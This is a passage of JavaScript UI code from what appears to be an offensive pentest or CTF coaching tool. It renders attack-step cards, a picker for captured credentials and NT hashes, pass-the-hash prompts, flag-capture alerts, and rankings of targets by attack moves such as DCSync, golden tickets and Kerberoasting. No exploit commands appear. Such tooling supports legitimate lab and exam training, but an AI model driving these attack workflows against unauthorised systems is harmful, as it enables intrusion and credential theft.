          var cid = c.id || (OBOL.creds && OBOL.creds.keyOf ? OBOL.creds.keyOf(c) : (c.user || c.username || ''));
          var isOn = (cIdx === selectedDeckIdx);
          var cDom = c.domain ? (c.domain + '\\') : '';
          var cUser = c.user || c.username || 'account';
          var sKind = (c.type === 'NT' || (c.nthash && !c.secret && !c.password)) ? 'NT Hash' : 'Password';
          return '<option value="' + U.attr(cid) + '"' + (isOn ? ' selected' : '') + '>' + esc(cDom + cUser + ' (' + sKind + ')') + '</option>';
        }).join('')
      + '</select>'
      + '</label>';

    // Single unified 5-Tab Strip right inside the 44px bar
    var barTabsHtml = '<div class="hero-op-bar-tabs" role="tablist" aria-label="Operator Deck Categories">'
      + tabs.map(function (tb) {
          var isOn = !!(deckOpen && selTab && selTab.id === tb.id);
          var rc = typeof tb.readyCount === 'number' ? tb.readyCount : 0;
          return '<button type="button" role="tab" class="hero-op-bar-tab tab-theme-' + esc(tb.id) + (isOn ? ' active' : '') + (rc > 0 ? ' has-ready' : '') + '"'
            + ' data-deck-tab="' + esc(tb.id) + '" aria-selected="' + (isOn ? 'true' : 'false') + '" title="' + U.attr(tb.title) + '">'
            + OBOL.ic(tb.icon || 'branch')
            + '<span class="hero-op-bar-tab-t">' + esc(tb.title) + '</span>'
            + '<span class="hero-op-bar-tab-cnt">' + rc + '</span>'
            + '</button>';
        }).join('')
      + '</div>';

    // Left column (.hero-op-lanes) + Right column (.hero-op-steps-pane)
    var lanesHtml = '<div class="hero-op-lanes" role="group" aria-label="Execution Lanes">'
      + lanes.map(function (ln) {
          var isLaneOn = !!(selLane && selLane.id === ln.id);
          var isDone = ln.status === 'done' || ln.done || /^done$/i.test(ln.badge || '');
          var isLocked = ln.status === 'locked';
          var stateCls = isLocked ? 'is-locked' : (isDone ? 'is-done is-ready' : 'is-ready');
          var bIcon = ln.badgeIcon ? OBOL.ic(ln.badgeIcon) : (isLocked ? OBOL.ic('lock') : OBOL.ic('check'));
          return '<button type="button" class="hero-op-lane-card ' + stateCls + (isLaneOn ? ' active' : '') + '"'
            + ' data-deck-lane="' + esc(ln.id) + '" data-deck-tab-id="' + esc(activeTabId) + '"'
            + ' aria-pressed="' + (isLaneOn ? 'true' : 'false') + '">'
            + '<div class="hero-op-lane-top">'
            + '<span class="hero-op-lane-title">' + esc(ln.title || ln.label || ln.id) + '</span>'
            + '<span class="hero-op-lane-badge ' + stateCls + '">' + bIcon + '<span>' + esc(ln.badge || (isLocked ? 'Locked' : 'Ready')) + '</span></span>'
            + '</div>'
            + (ln.sub ? '<div class="hero-op-lane-sub">' + esc(ln.sub) + '</div>' : '')
            + '</button>';
        }).join('')
      + '</div>';

    var deckTargetIp = (OBOL.store && OBOL.store.activeTarget && OBOL.store.activeTarget()) || (params && params.target) || '';
    var paneHtml = '<div class="hero-op-steps-pane">';
    if (selLane) {
      var laneSteps = selLane.steps || [];
      var activeStep = laneSteps.filter(function (s) { return (s.id || String(s.stepNum)) === _deckActiveStepId; })[0]
        || laneSteps.filter(function (s) { return !s.done; })[0]
        || laneSteps[0]
        || null;
      var selDone = selLane.status === 'done' || selLane.done || /^done$/i.test(selLane.badge || '');
      var selLocked = selLane.status === 'locked';
      var selStateCls = selLocked ? 'is-locked' : (selDone ? 'is-done is-ready' : 'is-ready');
      var selBadgeIc = selLane.badgeIcon ? OBOL.ic(selLane.badgeIcon) : (selLocked ? OBOL.ic('lock') : OBOL.ic('check'));

      paneHtml += '<div class="hero-op-pane-head">'
        + '<div class="hero-op-pane-titles">'
        + '<h3 class="hero-op-pane-title">' + esc(selLane.title || selLane.label || '') + '</h3>'
        + '<span class="hero-op-pane-inst">' + (selLocked ? ('Locked (' + esc(selLane.lockReason || 'Prerequisites not yet met') + ') · Previewing command templates') : 'Copy a step (or run steps in sequence) and click Paste Output') + '</span>'
        + '</div>'
        + '<span class="hero-op-lane-badge ' + selStateCls + '">' + selBadgeIc + '<span>' + esc(selLane.badge || (selLocked ? 'Locked' : 'Ready')) + '</span></span>'
        + '</div>';

      if (deck.needsBothFlagsOnHost && activeTabId === 'flags') {
        var flagAlertText = deck.localFlagCapturedRemotely
          ? 'user.txt was grabbed remotely - use "Capture Both User + Root Flags On-Host" for a combined exam proof screenshot'
          : 'Admin access achieved before user.txt was captured on-host - use "Capture Both User + Root Flags On-Host (One Shot)" to grab both flags in a single exam frame';
        paneHtml += '<div class="hero-op-callout is-flag-alert" role="note">'
          + '<span class="hero-op-callout-ic">' + OBOL.ic('flag') + '</span>'
          + '<span><strong>' + flagAlertText + '</strong></span>'
          + '</div>';
      }

      if (selLocked && selLane.lockReason) {
        paneHtml += '<div class="hero-op-callout is-locked-reason" role="note">'
          + '<span class="hero-op-callout-ic">' + OBOL.ic('lock') + '</span>'
          + '<span>' + esc(selLane.lockReason) + '</span>'
          + '</div>';
      }

      paneHtml += '<div class="hero-op-steps">';
      laneSteps.forEach(function (st, sIdx) {
        var stNum = st.stepNum || (sIdx + 1);
        var stId = st.id || ('step-' + stNum);
        var stLabel = st.label || st.title || ('Step ' + stNum);
        var stCmd = st.command || st.filled || '';
        var stNote = st.note || st.sub || '';
        var stLocus = st.locus === 'onhost' ? 'onhost' : 'remote';
        var isStActive = !!(activeStep && (activeStep.id || ('step-' + activeStep.stepNum)) === stId);

        var stStatusHtml = st.done
          ? '<span class="hero-op-step-status is-done">' + OBOL.ic('check') + '<span>Done</span></span>'
          : (selLocked
              ? '<span class="hero-op-step-status is-locked" title="' + U.attr(selLane.lockReason || 'Locked') + '">' + OBOL.ic('lock') + '<span>' + esc(selLane.badge || 'Locked') + '</span></span>'
              : (st.needsPrevStepPaste
                  ? '<span class="hero-op-step-status is-wait">' + OBOL.ic('clip') + '<span>Paste Prev Step First</span></span>'
                  : (st.isEducatedGuess
                      ? '<span class="hero-op-step-status is-guess" title="Educated Guess (Unverified Path) - run Locate step to confirm">' + (OBOL.ic('alert') || '!') + '<span>' + esc(st.guessBadge || 'Educated Guess') + '</span></span>'
                      : (st.verifiedPath
                          ? '<span class="hero-op-step-status is-ready is-verified" title="Flag path verified from evidence">' + OBOL.ic('zap') + '<span>Ready · Verified Path</span></span>'
                          : '<span class="hero-op-step-status is-ready">' + OBOL.ic('zap') + '<span>Ready</span></span>'))));

        var stLocusHtml = '<span class="hero-op-step-locus is-' + stLocus + '">'
          + OBOL.ic(stLocus === 'onhost' ? 'host' : 'box')
          + '<span>' + (stLocus === 'onhost' ? 'On Target' : 'From Kali') + '</span>'
          + '</span>';

        var variantsHtml = '';
        if (st.variants && st.variants.length > 1) {
          var vLbl = st.variantLabel || 'Tool:';
          variantsHtml = '<div class="hero-op-variants" role="group" aria-label="Swap variant">'
            + '<span class="hero-op-variants-k">' + esc(vLbl) + '</span>'
            + st.variants.map(function (v) {
                var isVarOn = st.selectedVariantId ? (v.id === st.selectedVariantId) : (v.command === stCmd);
                return '<button type="button" class="hero-op-variant-pill' + (isVarOn ? ' active' : '') + '"'
                  + ' data-deck-variant="' + esc(v.id) + '"'
                  + ' data-lane-id="' + esc(selLane.id) + '"'
                  + ' data-step-id="' + esc(stId) + '"'
                  + ' aria-pressed="' + (isVarOn ? 'true' : 'false') + '">'
                  + esc(v.label) + '</button>';
              }).join('')
            + '</div>';
        }

        var paramGroupsHtml = '';
        if (st.paramGroups && st.paramGroups.length) {
          paramGroupsHtml = st.paramGroups.map(function (pg) {
            return '<div class="hero-op-param-row" role="group" aria-label="' + U.attr(pg.label || pg.key) + '">'
              + '<span class="hero-op-param-k">' + esc(pg.label || pg.key) + '</span>'
              + (pg.options || []).map(function (opt) {
                  var isOptOn = (pg.active === opt.id);
                  var setAttr = opt.setParams ? (' data-deck-param-json="' + U.attr(JSON.stringify(opt.setParams)) + '"') : '';
                  return '<button type="button" class="hero-op-param-pill' + (isOptOn ? ' active' : '') + '"'
                    + ' data-deck-param="' + esc(pg.key) + '"'
                    + ' data-deck-param-val="' + esc(opt.id) + '"'
                    + setAttr
                    + ' aria-pressed="' + (isOptOn ? 'true' : 'false') + '">'
                    + '<span>' + esc(opt.label) + '</span>'
                    + (opt.sub ? '<span class="hero-op-param-pill-sub">· ' + esc(opt.sub) + '</span>' : '')
                    + '</button>';
                }).join('')
              + '</div>';
          }).join('');
        }

        var fillInputsHtml = '';
        if (st.fillInputs && st.fillInputs.length) {
          fillInputsHtml = '<div class="hero-op-fill-row">'
            + st.fillInputs.map(function (fi) {
                return '<label class="hero-op-fill-field">'
                  + '<span class="hero-op-fill-k">' + esc(fi.label || fi.key) + '</span>'
                  + '<input type="text" class="hero-op-fill-input" data-deck-param-input="' + esc(fi.key) + '"'
                  + ' value="' + U.attr(fi.value || '') + '"'
                  + ' placeholder="' + U.attr(fi.placeholder || '') + '"'
                  + ' autocomplete="off" spellcheck="false">'
                  + '</label>';
              }).join('')
            + '</div>';
        }

        var unfilled = (OBOL.command && typeof OBOL.command.unfilledTokens === 'function')
          ? OBOL.command.unfilledTokens(stCmd) : [];
        var fillable = unfilled.filter(function (t) { return !DERIVED_TOKENS[t]; });
        var fillRow = fillable.length
          ? '<div class="cmd-fill-row">' + fillable.map(function (t) {
              return '<label class="cmd-fill-lbl"><span>' + esc(FILL_LABEL[t] || t) + '</span>'
                + '<input class="cmd-fill" data-tok="' + esc(t) + '" placeholder="' + esc(FILL_PH[t] || ('value for ' + t)) + '" autocomplete="off" spellcheck="false"></label>';
            }).join('') + '</div>' : '';

        paneHtml += '<div class="hero-op-step step-n-' + ((stNum - 1) % 3 + 1) + (st.done ? ' is-done' : '') + (selLocked ? ' is-locked' : '') + (isStActive ? ' active' : '') + (st.needsPrevStepPaste ? ' is-wait' : '') + (st.isEducatedGuess ? ' is-guess' : '') + (fillable.length ? ' cmd-fillable' : '') + '"'
          + ' data-deck-step="' + esc(stId) + '"'
          + ' data-step-num="' + esc(String(stNum)) + '"'
          + ' data-step-label="' + U.attr(stLabel) + '"'
          + ' data-cmd="' + U.attr(stCmd) + '"'
          + ' data-locus="' + esc(stLocus) + '"'
          + (fillable.length ? ' data-tmpl="' + U.attr(stCmd) + '"' : '')
          + ' tabindex="0" role="group" aria-label="' + U.attr('Step ' + stNum + ': ' + stLabel) + '">'
          + '<div class="hero-op-step-head">'
          + '<span class="hero-op-step-num">' + stNum + '</span>'
          + '<span class="hero-op-step-label">' + esc(stLabel) + '</span>'
          + variantsHtml
          + stLocusHtml
          + stStatusHtml
          + '</div>'
          + paramGroupsHtml
          + fillInputsHtml
          + '<div class="ns-pc-cmd-row" data-copy="' + U.attr(stCmd) + '">'
          + '<pre class="cmd-run"><code class="cmd-run-code">' + esc(stCmd) + '</code></pre>'
          + '<div class="hero-op-step-actions">'
          + '<button type="button" class="btn-copy" data-copy="' + U.attr(stCmd) + '">' + OBOL.ic('copy') + ' Copy</button>'
          + '<button type="button" class="btn-deck-paste" data-deck-paste-step'
          + ' data-action="' + esc(selLane.actionId || '') + '"'
          + ' data-cmd="' + U.attr(stCmd) + '"'
          + ' data-locus="' + esc(stLocus) + '"'
          + ' data-step-label="' + U.attr('Step ' + stNum + ' · ' + stLabel) + '"'
          + ' data-target-ip="' + esc(deckTargetIp) + '"'
          + ' title="Open Quick-Paste modal for this step">' + OBOL.ic('clip') + ' Paste Output</button>'
          + '</div>'
          + '</div>'
          + fillRow
          + (stNote ? '<div class="hero-op-step-note">' + fmtNote(stNote) + '</div>' : '')
          + '</div>';
      });
      paneHtml += '</div>'; // .hero-op-steps
    }
    paneHtml += '</div>'; // .hero-op-steps-pane

    return '<div class="hero-op-deck-wrap deck-theme-' + esc(activeTabId) + (deckOpen ? ' is-open' : '') + (deck.unlocked ? ' is-unlocked' : ' is-locked-pre') + (deck.needsBothFlagsOnHost ? ' has-flag-alert' : '') + '" id="hero-op-deck" data-deck-active-tab="' + esc(activeTabId) + '">'
      + '<div class="hero-op-bar">'
      + '<div class="hero-op-bar-left">'
      + '<button type="button" class="hero-op-brand-btn" data-deck-toggle aria-expanded="' + (deckOpen ? 'true' : 'false') + '" aria-controls="hero-op-drawer">'
      + '<span class="hero-op-brand-ic">' + OBOL.ic('branch') + '</span>'
      + '<span class="hero-op-brand-title">OPERATOR DECK</span>'
      + '</button>'
      + idSelectHtml
      + '</div>'
      + barTabsHtml
      + '<div class="hero-op-bar-right">'
      + '<button type="button" class="hero-op-toggle-btn" data-deck-toggle aria-expanded="' + (deckOpen ? 'true' : 'false') + '" aria-controls="hero-op-drawer">'
      + (deckOpen ? 'Collapse ▴' : 'Expand ▾')
      + '</button>'
      + '</div>'
      + '</div>'
      + '<div class="hero-op-drawer" id="hero-op-drawer"' + (deckOpen ? '' : ' hidden') + '>'
      + '<div class="hero-op-workspace">'
      + lanesHtml
      + paneHtml
      + '</div>'
      + '</div>'
      + '</div>';
  }

  function findActionableSiblingRecommendation(eng, activeIp, facts, onFlow, compState, flagsOn) {
    if (!eng || !activeIp || (compState && compState.complete) || !Array.isArray(eng.targets) || eng.targets.length < 2) return null;
    if (!facts || facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('foothold.webshell')
      || facts.has('access.shell') || facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')
      || facts.has('winrm.authenticated') || facts.has('ssh.authenticated') || facts.has('rdp.authenticated')) {
      return null;
    }
    var top0 = onFlow && onFlow[0];
    var hasAclLead = _hasConfirmedAclLead(facts);
    var isConfirmedAdAbuseTop = !!(top0 && (
      /^(?:dcsync|own-domain-pth|lateral-exec|pass-the-ticket|golden-ticket|silver-ticket|delegation-abuse|shadow-credentials)$/.test(top0.id || '')
      || (/^(?:bloodyad-acl|ad-acl-abuse)$/.test(top0.id || '') && hasAclLead)
      || (top0.id === 'adcs-esc' && facts.has('adcs.vulnerable'))
      || (top0.id === 'gmsa-read' && facts.has('ad.gmsa'))
      || (top0.id === 'laps-read' && facts.has('ad.laps_readable'))
    ));
    var isSpeculativeOrEnumTop = !!(top0 && (
      /^(?:crack-|ad-path-manual$|ad-(?:user|anon|kerberoast|asrep|recycle-bin-enum|dc-identify|legacy-enum|psdotnet-enum)|recon-|nmap-|smb-share|ldap-deep-enum$|gmsa-read$|adcs-esc$|kerberoast$|asrep-roast$|kerberos-tickets$|trust-enum$|laps-read$|bloodhound-collect$|user-desc|password-spray|bloodyad-acl$|ad-acl-abuse$|spider-secrets$|edb-searchsploit-lookup$)/.test(top0.id || '')
    ));
    if (!top0 || isConfirmedAdAbuseTop || !isSpeculativeOrEnumTop) {
      return null;
    }
    var curDomVals = facts.values ? (facts.values('ad.domain_known') || []).concat(facts.values('host.domain') || []) : [];
    var curDom = String((curDomVals[0] && (curDomVals[0].domain || curDomVals[0].name)) || '').trim().toLowerCase();
    var best = null;
    eng.targets.forEach(function (t) {
      var tIp = String((t && (t.ip || t.id)) || '').trim();
      if (!tIp || tIp === activeIp) return;
      var tf = (OBOL.store && OBOL.store.factSetForTarget) ? OBOL.store.factSetForTarget(tIp) : null;
      if (!tf) return;
      var tComp = evaluateCompletionState(eng, tIp, tf, flagsOn);
      var hasUnrunPpl = !!(tComp && tComp.complete && _hasUnrunPostProofSweep(eng, tIp, tf));
      if (tComp && tComp.complete && !hasUnrunPpl) return;
      var hasMssqlSysadmin = tf.has('mssql.sysadmin') || (tf.has('db.admin') && (tf.values('db.admin') || []).some(function (v) { return !v || !v.engine || v.engine === 'mssql'; }));
      var hasDirectDbAdmin = tf.has('db.admin') && (tf.has('db.reachable') || tf.has('port:1433') || tf.has('port:5432'));
      var hasWinrmAuth = tf.has('winrm.authenticated');
      var hasSshAuth = tf.has('ssh.authenticated');
      var hasAdmin = tf.has('access.admin') || tf.has('access.system') || tf.has('access.root');
      var hasFoothold = tf.has('foothold.windows') || tf.has('foothold.linux') || tf.has('foothold.webshell');
      var score = 0, reason = '';
      if (hasUnrunPpl) { score = 68; reason = 'Unchecked ConsoleHost_history / post-proof loot sweep (post-proof-loot-sweep)'; }
      else if (hasMssqlSysadmin && !hasAdmin) { score = 100; reason = 'MSSQL sysadmin (mssql-xp-cmdshell)'; }
      else if (hasAdmin) { score = 95; reason = 'Administrative execution ready'; }
      else if (hasWinrmAuth) { score = 90; reason = 'WinRM authenticated shell ready'; }
      else if (hasSshAuth) { score = 85; reason = 'SSH authenticated shell ready'; }
      else if (hasFoothold) { score = 80; reason = 'Active shell foothold awaiting escalation'; }
      else if (hasDirectDbAdmin) { score = 75; reason = 'Database admin execution ready'; }
      else if (top0.id !== 'bloodhound-collect' && _hasActionableUnprobedMssql(eng, tIp, tf)) { score = 70; reason = 'Authenticated MSSQL session ready (check privileges / linked servers)'; }
      if (!score) return;
      var tDomVals = tf.values ? (tf.values('ad.domain_known') || []).concat(tf.values('host.domain') || []) : [];
      var tDom = String((tDomVals[0] && (tDomVals[0].domain || tDomVals[0].name)) || '').trim().toLowerCase();
      if (curDom && tDom && curDom === tDom) score += 20;
      if (activeIp.split('.').slice(0, 3).join('.') === tIp.split('.').slice(0, 3).join('.')) score += 5;
      if (!best || score > best.score) {
        best = { ip: tIp, hostname: (t && t.hostname) || '', reason: reason, topTitle: top0.title || top0.id, score: score };
      }
    });
    return best;
  }

  function render(ctx) {
    var c = computeCoach();
    var eng = c.eng, facts = c.facts, params = c.params, pack = c.pack;
    var onFlow = c.onFlow, comingUp = c.comingUp, reportChecks = c.reportChecks, locked = c.locked;
    var frontier = c.frontier, lens = c.lens, hiddenBy = c.hiddenBy, factCount = c.factCount, phaseName = c.phaseName;
    var flagsOn = (!OBOL.profile || !OBOL.profile.hasFlags || !eng) ? true : OBOL.profile.hasFlags(eng.profile);
    var compState = evaluateCompletionState(eng, c.target, facts, flagsOn);

    var opens = OBOL.pack.opensUpNext ? OBOL.pack.opensUpNext(facts, pack) : [];
    var opensCount = OBOL.pack.opensUpNext ? opens.length : locked.length;
    var html = '<section class="coach ns-coach-wrap">';
    // Retain the latest scoped result across renders and target switches. In All Targets mode (c.target === null),
    // show the engagement's most recent outcome rather than falling back to a stale completed params.target.
    var outcomeTarget = c.target || '';
    var topFlowActionId = (!compState.complete && onFlow.length && onFlow[0]) ? onFlow[0].id : '';
    var latestOutcome = (eng.activities || []).find(function (a) { return a && a.outcome && (!outcomeTarget || a.target === outcomeTarget); });
    var outcomeId = latestOutcome ? String(latestOutcome.target || '') + ':' + String(latestOutcome.at || '') : '';
    if (latestOutcome && !_dismissedOutcomes[outcomeId]) {
      var promptTgt = (latestOutcome.context && latestOutcome.context.target) || latestOutcome.target || outcomeTarget || '';
      var topForPromptTgt = (!compState.complete && onFlow.length)
        ? (onFlow.find(function (a) {
            if (!a) return false;
            var aTgt = (a.resolvedContext && a.resolvedContext.target) || a.target || '';
            return !promptTgt || !aTgt || aTgt === promptTgt;
          }) || onFlow[0])
        : null;
      html += renderCompactOutcomeWidget(latestOutcome, outcomeId, outcomeTarget, { topActionId: topFlowActionId, topAction: topForPromptTgt });
    }

    // hero
    var targetSelectorHtml = renderHeroTargetSelector(eng, c.target);
    var scopeLensHtml = renderHeroScopeLens(lens, hiddenBy);
    var heroKickerHtml = compState.complete
      ? ('<div class="coach-kicker">Status: <strong>' + (compState.allTargetsComplete ? 'Objective Complete' : 'Host Complete') + '</strong>'
        + '<span class="kicker-sep">·</span>'
        + '<span class="hero-ready-tag"><span class="ready-pulse">●</span> <strong>All Flags Secured</strong></span>'
        + (onFlow.length ? ('<span class="kicker-sep">·</span><span>' + onFlow.length + ' optional move' + (onFlow.length === 1 ? '' : 's') + ' available</span>') : '')
        + '</div>')
      : ('<div class="coach-kicker">Next Move · Frontier: <strong>' + esc(U.titleCase(phaseName)) + '</strong></div>');
    var heroH1 = compState.complete
      ? (compState.allTargetsComplete
          ? (compState.isMultiHost
              ? ('Objective Complete: ' + esc(compState.engagementLabel) + ' (' + compState.targetCount + ' / ' + compState.targetCount + ' Targets Resolved)')
              : ('Objective Complete: ' + esc(compState.targetLabel)))
          : ('Host Complete: ' + esc(compState.targetLabel) + ' (' + compState.unresolvedTargets.length + ' target' + (compState.unresolvedTargets.length === 1 ? '' : 's') + ' left)'))
      : (onFlow.length ? esc(onFlow[0].title) : 'Log evidence to unlock moves');
    var heroSub = compState.complete
      ? (compState.allTargetsComplete
          ? (compState.isMultiHost
              ? ('All ' + esc(compState.localLabel || 'local.txt') + ' and ' + esc(compState.rootLabel || 'proof.txt') + ' flags across ' + compState.targetCount + ' hosts are secured and verified. Copy individual or all flags below, export your report, or explore optional post-exploitation moves.')
              : ('Both ' + esc(compState.localLabel || 'user.txt') + ' and ' + esc(compState.rootLabel || 'root.txt') + ' are secured and verified. Export your report, review your findings, or explore optional post-exploitation moves below.'))
          : 'All flags are secured on this host. Switch to an unresolved target below to continue the engagement.')
      : (onFlow.length ? esc(U.firstSentence(onFlow[0].hypothesis || '')) : 'Paste tool output on the Evidence route (or add a fact) and the Cockpit ranks your next commands.');

    var mOpen = nsMultiOpen();
    var focusMode = nsFocusMode();
    var wsConfigured = OBOL.workspace.isConfigured(eng);
    var hasScanOrExecProgress = !!(facts && (
      facts.has('ports.open') || facts.has('scan.nmap.quick') || facts.has('scan.nmap.full') ||
      facts.has('foothold.windows') || facts.has('foothold.linux') || facts.has('access.shell') ||
      facts.has('access.admin') || facts.has('access.system') || facts.has('access.root')
    )) || !!((eng.workspace && Array.isArray(eng.workspace.files) && eng.workspace.files.length > 0));
    var wsPending = wsConfigured && !((eng.ui || {}).wsScaffoldDone) && !((eng.workspace || {}).setupDone) && !hasScanOrExecProgress;
    var pthCalloutHtml = (params && params.nthash && !params.password)
      ? ('<div class="coach-pth-callout"><strong>Pass-the-Hash Active:</strong> Commands for <code>' + esc(params.username || params.user || 'selected account') + '</code> are automatically filled with <code>-H</code> / <code>-hashes</code>.</div>')
      : '';

    var heroWsHtml = '';
    if (wsConfigured && !wsPending) {
      var scaffoldCompact = OBOL.workspace.scaffold(eng);
      var wsRootCompact = OBOL.workspace.tokens(eng).root || '~/ctf';
      heroWsHtml = '<div class="ws-compact">'
        + '<span class="ws-compact-l">' + OBOL.ic('folder') + ' Working directory: <code title="' + U.attr(wsRootCompact) + '">' + esc(wsRootCompact) + '</code></span>'
        + '<button type="button" class="btn-copy ws-compact-copy" data-copy="' + U.attr(scaffoldCompact) + '">' + OBOL.ic('copy') + ' Copy mkdir &amp;&amp; cd</button>'
        + '</div>';
    }
    var heroControlsHtml = '';
    if (onFlow.length && !compState.complete) {
      heroControlsHtml = '<div class="ns-controls" role="group" aria-label="Card display options">';
      if (onFlow.length > 1) {
        heroControlsHtml += '<button type="button" id="ns-multiopen" class="hero-pill-toggle ns-multi-toggle' + (mOpen ? ' on' : '') + '" aria-pressed="' + (mOpen ? 'true' : 'false') + '" title="Keep multiple move cards expanded at the same time">'
          + '<span class="hero-pill-dot" aria-hidden="true"></span><span>Keep Cards Open</span></button>'
          + (mOpen ? '<button type="button" class="ns-collapse-others hero-pill-collapse" data-ns-collapse title="Collapse all open cards back to the active one">Collapse To One</button>' : '');
      }
      heroControlsHtml += '<button type="button" id="ns-focusmode" class="hero-pill-toggle ns-focus-toggle' + (focusMode ? ' on' : '') + '" aria-pressed="' + (focusMode ? 'true' : 'false') + '" title="Show only the lead runnable command on each card">'
        + '<span class="hero-pill-dot" aria-hidden="true"></span><span>Focus Mode</span></button>'
        + '</div>';
    }
    var heroCenterHtml = heroControlsHtml
      ? ('<div class="coach-hero-center hero-utility-row">' + heroControlsHtml + '</div>')
      : '';

    html += '<div class="coach-hero' + (compState.complete ? ' coach-hero-complete' : '') + '">'
      + '<div class="coach-hero-top">'
      + '<div class="coach-hero-top-left">' + heroKickerHtml + targetSelectorHtml + scopeLensHtml + heroWsHtml + '</div>'
      + '</div>'
      + '<div class="coach-hero-body">'
      + '<div class="coach-hero-main">'
      + '<h1 class="coach-h1">' + heroH1 + '</h1>'
      + '<p class="coach-sub">' + heroSub + '</p>'
      + pthCalloutHtml
      + '</div>'
      + heroCenterHtml
      + '<div class="coach-hero-aside">'
      + '<div class="coach-metrics-deck">'
      + '<div class="metric-group metric-group-moves">'
      + '<div class="metric-group-h" title="How many moves your proven facts have unlocked or are 1 step from unlocking">Moves Unlocked &amp; Upcoming</div>'
      + '<div class="coach-metrics">'
      + '<div class="metric metric-ready" title="Unlocked moves ready to run right now"><span class="metric-n">' + onFlow.length + '</span><span class="metric-l">' + (compState.complete ? 'Optional Moves' : 'Moves Ready') + '</span></div>'
      + '<div class="metric metric-coming" title="Unlocked moves queued for a later phase"><span class="metric-n">' + comingUp.length + '</span><span class="metric-l">Coming Up</span></div>'
      + '<div class="metric metric-opens" title="Locked moves that are 1 fact away from unlocking"><span class="metric-n">' + opensCount + '</span><span class="metric-l">Opens Up Next</span></div>'
      + '</div></div>'
      + '<div class="metric-group metric-group-facts">'
      + '<div class="metric-group-h" title="Total facts derived from terminal output pasted into OBOL on this engagement">From Pastes</div>'
      + '<div class="coach-metrics">'
      + '<div class="metric metric-facts" title="Facts derived from terminal output you pasted into OBOL on this engagement"><span class="metric-n">' + factCount + '</span><span class="metric-l">Derived Facts</span></div>'
      + '</div></div>'
      + '</div></div></div>'
      + renderHeroOperatorDeck(facts, params, eng)
      + '</div>';

    var campId = c.campId || 'all';
    var campTrack = c.campTrack || null;
    var hiddenByCamp = c.hiddenByCamp || 0;

    html += '<div class="coach-campaign-bar" id="coach-campaign-bar">'
      + '<div class="campaign-bar-inner">'
      + '<div class="campaign-selector-wrap">'
      + '<span class="campaign-label"><span class="campaign-icon" aria-hidden="true">' + (OBOL.ic ? OBOL.ic('crosshair') : '') + '</span> Playbook:</span>'
      + '<select id="coach-campaign-select" class="campaign-select" aria-label="Campaign Playbook Filter">'
      + '<option value="all"' + (campId === 'all' ? ' selected' : '') + '>All Campaigns (Full Arsenal)</option>'
      + '<option value="ad-chain"' + (campId === 'ad-chain' ? ' selected' : '') + '>Active Directory Attack Path</option>'
      + '<option value="web-foothold"' + (campId === 'web-foothold' ? ' selected' : '') + '>Web to Initial Foothold</option>'
      + '<option value="win-privesc"' + (campId === 'win-privesc' ? ' selected' : '') + '>Windows Privilege Escalation</option>'
      + '<option value="linux-privesc"' + (campId === 'linux-privesc' ? ' selected' : '') + '>Linux Privilege Escalation</option>'
      + '<option value="lateral-pivot"' + (campId === 'lateral-pivot' ? ' selected' : '') + '>Lateral Movement & Pivoting</option>'
      + '</select>'
      + '</div>'
      + renderCampaignProgression(facts, campId)
      + '</div>'
      + (campTrack ? ('<div class="campaign-desc">' + esc(campTrack.description) + '</div>') : '')
      + (hiddenByCamp ? ('<div class="campaign-filter-hint">Showing moves for <strong>' + esc(campTrack.name) + '</strong> (' + hiddenByCamp + ' other moves filtered). Select <strong>All Campaigns</strong> to see full arsenal.</div>') : '')
      + '</div>';

    html += defenseAdvisory(facts);

    // one-time workspace scaffold: create the output tree once, then every command below writes
    // into it and tells you which file to attach. Soft-gates the move cards until the operator
    // copies the setup command or explicitly opts out, preventing "No such file or directory" errors.
    if (wsPending) {
      var scaffold = OBOL.workspace.scaffold(eng);
      var wsTokens = OBOL.workspace.tokens(eng);
      var scandir = wsTokens.scandir;
      var wsRoot = wsTokens.root || '~/ctf';
      var stamp = OBOL.workspace.promptStamp ? OBOL.workspace.promptStamp((params || {}).lhost_iface || '') : (OBOL.workspace.PROMPT_STAMP_ZSH || '');
      html += '<div class="ws-banner is-glow">'
        + '<div class="ws-banner-top">'
        + '<span class="ns-suggested">STEP 0 · RUN THIS FIRST</span>'
        + '<span class="ns-chip">KALI WORKSPACE</span>'
        + '<span class="ns-chip ns-chip-tgt">' + esc(wsRoot) + '</span>'
        + '<span class="ws-banner-rank">#0</span>'
        + '</div>'
        + '<div class="ws-banner-h">' + OBOL.ic('folder') + ' Set up your working directory, run this once on your Kali box</div>'
        + '<div class="ws-banner-note ws-banner-sub">Every command below writes directly into relative folders (<code>' + esc(scandir) + '</code>, <code>loot/</code>, <code>exploit/</code>, <code>www/</code>, <code>proof/</code>). Run this once in your Kali terminal before starting so scans do not fail with "No such file or directory".</div>'
        + '<div class="ws-cmd-row ws-copy-unlock" data-copy="' + U.attr(scaffold) + '" title="Click to copy command and unlock moves">'
        + '<pre class="cmd-run"><code>' + esc(scaffold) + '</code></pre>'
        + '<span class="ws-cmd-copy">' + OBOL.ic('copy') + '</span>'
        + '</div>'
        + '<div class="ws-banner-actions">'
        + '<button type="button" class="btn-primary ws-copy-unlock" data-copy="' + U.attr(scaffold) + '">' + OBOL.ic('copy') + ' Copy Command &amp; Unlock Moves</button>'
        + '<button type="button" class="btn-ghost ws-done">I Already Ran This</button>'
        + '<button type="button" class="ws-skip ws-done">Opt Out / Skip Setup</button>'
        + '</div>'
        + (stamp
          ? ('<details class="ws-stamp"><summary>Optional: stamp your prompt with the time + VPN IP <span class="ev-import-tag">Recommended</span></summary>'
            + '<div class="ws-banner-note">Paste this into <code>~/.zshrc</code> once. It prints a dim <code>[UTC time] [tun0:IP]</code> line before each prompt (your prompt is untouched), so later you can paste your <strong>whole session</strong> into Evidence and OBOL orders it correctly and auto-fills your <code>{{lhost}}</code>.</div>'
            + '<pre class="cmd-run"><code>' + esc(stamp) + '</code></pre>'
            + '<div class="ws-banner-actions"><button type="button" class="btn-copy" data-copy="' + U.attr(stamp) + '">Copy Prompt Stamp</button></div>'
            + '</details>')
          : '')
        + '</div>';
    }

    // ---- the two-column coach: ranked card grid (left) + field-notes canvas (right) ----
    // Resolve the open card from the persisted selection, validating it against the live set; default to
    // the #1 ready move so the canvas is never empty and the recommended path is zero-click.
    var curRenderTargetIp = String(c.target || (params && params.target) || '').trim();
    var curRenderTarget = (eng ? (eng.id || '') : '') + ':' + curRenderTargetIp;
    var curRenderActLen = (eng && Array.isArray(eng.activities)) ? eng.activities.length : 0;
    if (nsSel._renderTarget && nsSel._renderTarget !== curRenderTarget) {
